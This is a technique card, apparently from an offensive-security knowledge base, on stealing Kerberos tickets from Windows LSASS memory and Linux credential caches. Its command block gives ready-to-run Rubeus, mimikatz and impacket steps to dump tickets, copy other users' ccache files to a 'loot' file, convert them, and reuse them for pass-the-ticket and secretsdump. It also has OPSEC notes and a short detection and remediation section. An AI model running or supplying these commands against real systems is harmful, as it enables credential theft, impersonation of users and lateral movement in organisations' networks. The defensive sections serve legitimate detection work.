---
id: CA-KERBEROS-TICKET-EXTRACTION
title: "Kerberos Ticket Extraction (Rubeus/Mimikatz dump, ccache/kirbi theft)"
category: credential-access
attack: ["T1558", "T1550.003"]
platforms: ["windows", "ad", "linux"]
tags: ["kerberos", "rubeus", "pass-the-ticket", "ccache", "kirbi"]
tools: ["Rubeus", "mimikatz", "impacket", "klist"]
risk: high
---
# Kerberos Ticket Extraction (Rubeus/Mimikatz dump, ccache/kirbi theft)

> **ATT&CK:** T1558, T1550.003 · **Category:** Credential Access · **Platforms:** windows, ad, linux · **OPSEC risk:** high

## Overview

Active Kerberos tickets (TGTs and service tickets) live in LSA memory on Windows and in credential caches on Linux (/tmp/krb5cc_<UID>, KEYRING, KCM). Extracting them lets you impersonate the owning user without their password via pass-the-ticket, and a captured TGT grants broad access until it expires. On Windows you dump from memory with Rubeus or mimikatz; on Linux you steal the ccache file directly, converting between .kirbi and ccache formats as needed.

## Commands

```bash
# Dump cached tickets as base64 .kirbi; SYSTEM sees all sessions, otherwise only the current user's.
Rubeus.exe dump /nowrap
# Print a summary table of tickets (user, service, expiry) to choose targets before dumping.
Rubeus.exe triage
# Export every in-memory ticket to .kirbi files on disk.
mimikatz.exe "privilege::debug" "sekurlsa::tickets /export" exit
# Linux: copy another session's credential cache (root needed for other UIDs).
cp "${KRB5CCNAME#FILE:}" /tmp/loot.ccache  # or /tmp/krb5cc_<UID>
# Convert a Windows .kirbi ticket to a Linux ccache (and vice-versa).
impacket-ticketConverter ticket.kirbi ticket.ccache
# Reuse a stolen TGT on Linux to authenticate to a target (pass-the-ticket).
export KRB5CCNAME=/tmp/loot.ccache; impacket-secretsdump -k -no-pass <DOMAIN>/<USER>@<TARGET>
# Inject a stolen ticket into the current Windows logon session for immediate reuse.
Rubeus.exe ptt /ticket:<BASE64_KIRBI>
```

## Detection & OPSEC

Dumping all sessions' tickets needs SYSTEM/SeTcbPrivilege; Rubeus and mimikatz open an LSASS handle (Sysmon EID 10 and EDR LSASS-access rules) and are heavily signatured. Extraction is quiet on the wire, but reuse is detectable: service-ticket requests (4769) and TGS usage appear from a host/user that never legitimately requested them, and anomalies such as RC4 downgrade or a ticket presented off its origin host stand out. On Linux, reading /tmp/krb5cc_*, KEYRING or KCM caches for other users requires root and can trip auditd file-access rules; harvesting KEYRING-stored tickets needs extra tooling.

## Remediation

Enable Credential Guard to isolate TGT session keys in LSAIso, keep ticket lifetimes short, and disable unconstrained delegation. Store Linux credential caches in the kernel KEYRING or SSSD KCM with restrictive permissions instead of world-accessible /tmp files. Alert on LSASS handle opens by non-system processes, abnormal 4769 volume/encryption-type/source-host patterns, and tickets used from unexpected endpoints. Enforce smart-card / FIDO2 logon for tier-0 accounts and minimise privileged logons onto lower-tier hosts.

## References

- https://attack.mitre.org/techniques/T1558/
- https://attack.mitre.org/techniques/T1550/003/
- https://github.com/GhostPack/Rubeus

